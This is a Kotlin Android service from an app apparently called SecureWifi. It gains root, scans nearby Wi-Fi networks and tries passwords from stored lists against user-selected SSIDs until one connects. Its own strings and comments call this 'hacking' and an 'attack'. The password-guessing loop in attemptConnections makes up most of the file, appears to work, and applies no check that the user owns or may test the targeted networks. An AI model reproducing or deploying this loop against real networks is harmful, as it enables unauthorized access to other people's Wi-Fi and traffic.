package com.practice.securewifi.check.service

import android.Manifest
import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.net.wifi.ScanResult
import android.net.wifi.WifiManager
import android.os.*
import androidx.annotation.RequiresApi
import androidx.core.app.NotificationCompat
import androidx.core.app.NotificationManagerCompat
import androidx.core.content.ContextCompat
import com.practice.securewifi.R
import com.practice.securewifi.app.MainActivity
import com.practice.securewifi.check.Command
import com.practice.securewifi.check.UpdateListener
import com.practice.securewifi.check.connection.LegacyWifiConnector
import com.practice.securewifi.check.connection.RootWifiConnector
import com.practice.securewifi.check.connection.ScannedNetwork
import com.practice.securewifi.check.connection.WifiConnector
import com.practice.securewifi.check.connection.WifiSecurityType
import com.practice.securewifi.check.interactor.PasswordListsInteractor
import com.practice.securewifi.check.interactor.SelectedWifiesInteractor
import com.practice.securewifi.check.interactor.TriedPasswordsInteractor
import com.practice.securewifi.check.interactor.WifiCheckResultInteractor
import com.practice.securewifi.check.model.AttackSpeed
import com.practice.securewifi.check.repository.AttackSpeedRepository
import com.practice.securewifi.core.root.RootShell
import com.practice.securewifi.core.util.WifiManagerProvider
import com.practice.securewifi.data.entity.WifiCheckResult
import com.practice.securewifi.scan_feature.WifiScanManager
import kotlinx.coroutines.*
import org.koin.android.ext.android.inject
import timber.log.Timber
import kotlin.coroutines.resume

class ConnectionService : Service() {

    private var connection: Job = Job()

    private lateinit var wifiManager: WifiManager

    private var wifiScanManager: WifiScanManager? = null

    private var connector: WifiConnector? = null

    private val triedPasswordsInteractor: TriedPasswordsInteractor by inject()

    private val wifiCheckResultInteractor: WifiCheckResultInteractor by inject()

    private val selectedWifiesInteractor: SelectedWifiesInteractor by inject()

    private val attackSpeedRepository: AttackSpeedRepository by inject()

    private lateinit var binder: LocalBinder

    private lateinit var notificationChannel: String

    private var updateListener: UpdateListener? = null

    private val serviceJob = SupervisorJob()
    private val coroutineScope = CoroutineScope(serviceJob + Dispatchers.IO)

    private var latestCommand: Command = Command.StartConnections
    private var latestMessage: Command? = null

    private val passwordListsInteractor by inject<PasswordListsInteractor>()

    inner class LocalBinder : Binder() {
        val service: ConnectionService = this@ConnectionService
    }

    fun addListener(listener: UpdateListener) {
        updateListener = listener
    }

    fun getLatestData(): Pair<Command, Command?> {
        return Pair(latestCommand, latestMessage)
    }

    override fun onCreate() {
        wifiManager = WifiManagerProvider.getWifiManager(applicationContext)

        binder = LocalBinder()

        connection.cancel()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        createNotification()
        if (!connection.isActive) {
            update(Command.PrepareForConnections)
            connection = coroutineScope.launch {
                runSecurityCheck()
            }
        } else {
            stopConnections()
        }
        return START_NOT_STICKY
    }

    override fun onDestroy() {
        wifiScanManager?.stop()
        connection.cancel()
        serviceJob.cancel()
        // Close the root shell / temporary supplicant network off the main thread so
        // a pending root command can never block the UI thread.
        val connectorToClose = connector
        connector = null
        Thread {
            try {
                connectorToClose?.close()
            } catch (_: Exception) {
            }
            RootShell.close()
        }.apply {
            isDaemon = true
            name = "SecureWifi-RootCleanup"
            start()
        }
        super.onDestroy()
    }

    override fun onRebind(intent: Intent?) {
        update(latestCommand)
        latestMessage?.let {
            update(it)
        }
        super.onRebind(intent)
    }

    override fun onBind(intent: Intent?): IBinder {
        update(latestCommand)
        latestMessage?.let {
            update(it)
        }
        return binder
    }

    private fun createNotification() {
        val intent = Intent(this, MainActivity::class.java)
        intent.action = Intent.ACTION_MAIN
        intent.addCategory(Intent.CATEGORY_LAUNCHER)
        val pendingIntent = PendingIntent.getActivity(this, 0, intent, PendingIntent.FLAG_IMMUTABLE)

        notificationChannel = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            createNotificationChannel("my_service", "My Background Service")
        } else {
            // If earlier version channel ID is not used
            // https://developer.android.com/reference/android/support/v4/app/NotificationCompat.Builder.html#NotificationCompat.Builder(android.content.Context)
            ""
        }

        val notification = NotificationCompat.Builder(
            this,
            notificationChannel
        )
            .setContentTitle(getText(R.string.performing_connections))
            .setContentText(getText(R.string.starting_scan))
            .setSmallIcon(R.drawable.wifi_password)
            .setContentIntent(pendingIntent)
            .build()

        startForeground(PERSISTENT_NOTIFICATION_ID, notification)
    }

    private fun updateNotification(contentTitle: CharSequence, contentText: CharSequence) {
        val intent = Intent(this, MainActivity::class.java)
        intent.action = Intent.ACTION_MAIN
        intent.addCategory(Intent.CATEGORY_LAUNCHER)
        val pendingIntent = PendingIntent.getActivity(
            this,
            0,
            intent,
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )
        val notification = NotificationCompat.Builder(
            this,
            notificationChannel
        )
            .setContentTitle(contentTitle)
            .setContentText(contentText)
            .setSmallIcon(R.drawable.wifi_password)
            .setContentIntent(pendingIntent)
            .build()

        val mNotificationManager = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        mNotificationManager.notify(PERSISTENT_NOTIFICATION_ID, notification)
    }

    private fun showNotification(contentTitle: CharSequence?, contentText: CharSequence) {
        val intent = Intent(this, MainActivity::class.java)
        intent.action = Intent.ACTION_MAIN
        intent.addCategory(Intent.CATEGORY_LAUNCHER)
        val pendingIntent = PendingIntent.getActivity(
            this,
            0,
            intent,
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )
        val notification = NotificationCompat.Builder(
            this,
            notificationChannel
        )
            .setContentTitle(contentTitle)
            .setContentText(contentText)
            .setSmallIcon(R.drawable.wifi_password)
            .setPriority(NotificationCompat.PRIORITY_DEFAULT)
            .setContentIntent(pendingIntent)
            .build()
        with(NotificationManagerCompat.from(this)) {
            if (ContextCompat.checkSelfPermission(
                    applicationContext,
                    Manifest.permission.POST_NOTIFICATIONS
                ) == PackageManager.PERMISSION_GRANTED
            ) {
                // notificationId is a unique int for each notification
                notify(DISMISSABLE_NOTIFICATION_ID, notification)
            }
        }
    }

    @RequiresApi(Build.VERSION_CODES.O)
    private fun createNotificationChannel(channelId: String, channelName: String): String {
        val chan = NotificationChannel(
            channelId,
            channelName, NotificationManager.IMPORTANCE_NONE
        )
        chan.lightColor = Color.BLUE
        chan.lockscreenVisibility = Notification.VISIBILITY_PRIVATE
        val service = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        service.createNotificationChannel(chan)
        return channelId
    }

    private suspend fun runSecurityCheck() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                update(Command.ShowMessageToUser(getString(R.string.requesting_root)))
                val hasRoot = RootShell.requestRoot()
                if (!hasRoot) {
                    update(Command.ShowMessageToUser(getString(R.string.root_required)))
                    return
                }
                update(Command.ShowMessageToUser(getString(R.string.starting_scan)))
                ensureWifiEnabled()
            } else {
                update(Command.ShowMessageToUser(getString(R.string.starting_scan)))
                @Suppress("DEPRECATION")
                wifiManager.isWifiEnabled = true
            }

            val scanResults = scanForNearbyWifi()
            if (scanResults == null) {
                update(Command.ShowMessageToUser(getString(R.string.scan_failure)))
                return
            }

            val wifiConnector = createConnector()
            connector = wifiConnector
            if (!wifiConnector.hasBackend()) {
                update(Command.ShowMessageToUser(getString(R.string.root_wifi_control_unavailable)))
                return
            }

            val selectedSsids = selectedWifiesInteractor.getSelectedWifiesSsids()
            if (selectedSsids.isEmpty()) {
                update(Command.ShowMessageToUser(getString(R.string.no_wifi_selected)))
                return
            }

            val selectedNetworks = getSelectedNetworks(scanResults, selectedSsids)
            if (selectedNetworks.isEmpty()) {
                Timber.tag(TAG).w(
                    "None of the %d selected networks were in the %d scan results",
                    selectedSsids.size,
                    scanResults.size
                )
                update(
                    Command.ShowMessageToUser(
                        getString(R.string.no_selected_networks_nearby)
                    )
                )
                return
            }
            attemptConnections(wifiConnector, selectedNetworks)
        } catch (e: CancellationException) {
            throw e
        } catch (e: Exception) {
            Timber.tag(TAG).e(e)
            update(Command.ShowMessageToUser(getString(R.string.connection_start_failure)))
        } finally {
            withContext(NonCancellable) {
                try {
                    connector?.close()
                } catch (_: Exception) {
                }
                connector = null
                wifiScanManager?.stop()
                RootShell.close()
                withContext(Dispatchers.Main) {
                    finishSession()
                }
            }
        }
    }

    private fun createConnector(): WifiConnector {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            RootWifiConnector()
        } else {
            LegacyWifiConnector(wifiManager)
        }
    }

    private suspend fun ensureWifiEnabled() {
        if (wifiManager.isWifiEnabled) return
        RootShell.exec("cmd wifi set-wifi-enabled enabled", 8_000)
        RootShell.exec("svc wifi enable", 8_000)
        withTimeoutOrNull(WIFI_ENABLE_TIMEOUT) {
            while (!wifiManager.isWifiEnabled) {
                delay(250)
            }
        }
        delay(500)
    }

    private suspend fun scanForNearbyWifi(): List<ScanResult>? {
        return withTimeoutOrNull(SCAN_TIMEOUT) {
            suspendCancellableCoroutine<List<ScanResult>?> { continuation ->
                val scanManager = object : WifiScanManager(this@ConnectionService) {
                    override fun onScanSuccess(scanResults: List<ScanResult>) {
                        wifiScanManager?.stop()
                        if (continuation.isActive) continuation.resume(scanResults)
                    }

                    override fun onScanFailure(oldScanResults: List<ScanResult>) {
                        wifiScanManager?.stop()
                        if (continuation.isActive) {
                            continuation.resume(oldScanResults.ifEmpty { null })
                        }
                    }
                }
                wifiScanManager = scanManager
                continuation.invokeOnCancellation { wifiScanManager?.stop() }
                try {
                    scanManager.startScan()
                } catch (e: SecurityException) {
                    Timber.tag(TAG).e(e)
                    wifiScanManager?.stop()
                    if (continuation.isActive) continuation.resume(null)
                }
            }
        }
    }

    private fun getSelectedNetworks(
        nearbyWifiPoints: List<ScanResult>,
        selectedSsids: List<String>
    ): List<ScannedNetwork> {
        return nearbyWifiPoints
            .sortedByDescending { scanResult ->
                scanResult.level
            }
            .filter { scanResult ->
                selectedSsids.contains(scanResult.SSID)
            }
            .distinctBy { it.SSID }
            .map { scanResult ->
                ScannedNetwork(
                    ssid = scanResult.SSID,
                    securityType = WifiSecurityType.fromCapabilities(scanResult.capabilities)
                )
            }
    }

    private suspend fun waitForConnection(
        connector: WifiConnector,
        ssid: String,
        attackSpeed: AttackSpeed
    ): Boolean {
        val deadline = SystemClock.elapsedRealtime() + attackSpeed.timeoutMs
        while (SystemClock.elapsedRealtime() < deadline) {
            delay(attackSpeed.pollIntervalMs)
            if (connector.isConnectedTo(ssid)) return true
        }
        return false
    }

    private suspend fun attemptConnections(
        connector: WifiConnector,
        networks: List<ScannedNetwork>
    ) {
        val attackSpeed = attackSpeedRepository.getAttackSpeed()
        var correctPassword = ""
        var passwordCountNeeded = 0
        var foundPassword = false

        withContext(Dispatchers.Main) {
            update(Command.StartConnections)
        }

        var networkCount = 0
        var totalAttempts = 0
        for (network in networks) {
            networkCount++
            // If password was found during this search
            if (foundPassword) break

            val networkSSID = network.ssid
            val wifi = wifiCheckResultInteractor.getWifiCheckResult(networkSSID)
            // If this network hasn't ever been a subject to hacking, save it
            if (wifi == null) {
                wifiCheckResultInteractor.insertWifiCheckResult(WifiCheckResult(networkSSID, null))
            }
            val networkPasswords = passwordListsInteractor.getPasswordsForSsid(networkSSID)
            var passwordCount = 0

            // Make sure we are not already connected to the target network with a
            // previously saved password, otherwise the first attempt would look successful.
            if (connector.isConnectedTo(networkSSID)) {
                connector.disconnect(networkSSID)
                delay(DISCONNECT_DELAY)
            }

            for (networkPass in networkPasswords) {
                passwordCount++

                // Always retry passwords from the selected lists on every check, so a
                // previous run that was interrupted or failed does not silently turn
                // the next Check into a no-op.
                withContext(Dispatchers.Main) {
                    update(
                        Command.ShowMessageToUser(
                            getString(
                                R.string.attempting_to_connect,
                                networkSSID,
                                networkCount, // count of networks already checked
                                networks.size, // count of networks need to be checked
                                networkPass, // password currently being tried
                                passwordCount, // count of passwords already tried
                                networkPasswords.size, // password count for wifi
                                attackSpeed.estimatedPerMinute // passwords a minute
                            )
                        )
                    )
                    updateNotification(
                        getString(R.string.performing_connections),
                        getString(
                            R.string.attempting_to_connect_notification,
                            networkSSID,
                            networkCount, // count of networks already checked
                            networks.size, // count of networks need to be checked
                            networkPass, // password currently being tried
                            passwordCount, // count of passwords already tried
                            networkPasswords.size // password count for wifi
                        )
                    )
                }

                totalAttempts++
                val connected = withContext(Dispatchers.IO) {
                    if (!connector.connect(networkSSID, networkPass, network.securityType)) {
                        false
                    } else {
                        waitForConnection(connector, networkSSID, attackSpeed)
                    }
                }

                triedPasswordsInteractor.insertAttemptedPasswordForWifi(
                    networkPass,
                    networkSSID,
                )

                if (connected) {
                    foundPassword = true
                    correctPassword = networkPass
                    passwordCountNeeded = passwordCount
                    wifiCheckResultInteractor.insertWifiCheckResult(
                        WifiCheckResult(
                            networkSSID,
                            correctPassword
                        )
                    )
                    break
                } else {
                    connector.onAttemptFailed()
                }
            }
            if (foundPassword) {
                withContext(Dispatchers.Main) {
                    update(
                        Command.ShowMessageToUser(
                            getString(
                                R.string.password_hacking_results,
                                networkSSID,
                                correctPassword,
                                passwordCountNeeded
                            )
                        )
                    )
                    showNotification(
                        getString(R.string.connection_attempts_ended_success),
                        getString(
                            R.string.password_hacking_results_notification,
                            networkSSID,
                            correctPassword
                        )
                    )
                }
            }
        }
        if (!foundPassword) {
            val messageRes = if (totalAttempts == 0) {
                R.string.no_passwords_to_try
            } else {
                R.string.couldnt_find_password
            }
            withContext(Dispatchers.Main) {
                update(
                    Command.ShowMessageToUser(
                        getString(messageRes)
                    )
                )
                showNotification(
                    getString(R.string.connection_attempts_ended_nothing_found),
                    getString(R.string.couldnt_find_password_notification)
                )
            }
        }
    }

    private fun finishSession() {
        update(Command.StopConnections)
        stopForegroundService()
    }

    private fun stopConnections() {
        connection.cancel()
        wifiScanManager?.stop()
        finishSession()
    }

    private fun stopForegroundService() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            stopForeground(STOP_FOREGROUND_REMOVE)
        }
        stopSelf()
    }

    private fun update(command: Command) {
        updateListener?.onUpdate(command)
        if (command is Command.ShowMessageToUser) {
            latestMessage = command
        } else {
            latestCommand = command
        }
    }

    companion object {

        private const val PERSISTENT_NOTIFICATION_ID = 23

        private const val DISMISSABLE_NOTIFICATION_ID = 1235

        private const val DISCONNECT_DELAY = 500L

        private const val SCAN_TIMEOUT = 15_000L

        private const val WIFI_ENABLE_TIMEOUT = 5000L

        val TAG: String = ConnectionService::class.java.simpleName
    }
}
